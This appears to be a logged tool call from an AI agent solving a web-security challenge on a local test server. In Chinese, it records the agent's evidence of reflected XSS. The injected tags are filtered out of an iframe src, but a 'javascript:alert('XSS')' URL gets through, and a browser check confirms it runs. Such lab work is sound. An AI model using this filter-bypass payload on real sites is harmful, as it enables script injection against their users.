# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:32956/page 的 url 查询参数反射进 \u003ciframe src=\"...\"\u003e。服务端过滤/删除 \u003c、\u003e、双引号（payload \"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e 回显为 src=\"scriptalert('XSS')/script\"）。使用 payload url=javascript:alert('XSS') 未被过滤，响应中为 \u003ciframe src=\"javascript:alert('XSS')\"\u003e\u003c/iframe\u003e；用 use_browser 打开 http://127.0.0.1:32956/page?url=javascript:alert('XSS') 捕获原生对话框 dialog_type=alert, dialog_message=\"XSS\"，确认任意 JS 在目标源执行成功（反射型 XSS，alert('XSS') 达成）。","evidence_id":"xss-dalgona-circle-alert-executed","identifier":"save_xss_executed_evidence","tool_name":"use_browser"}
```

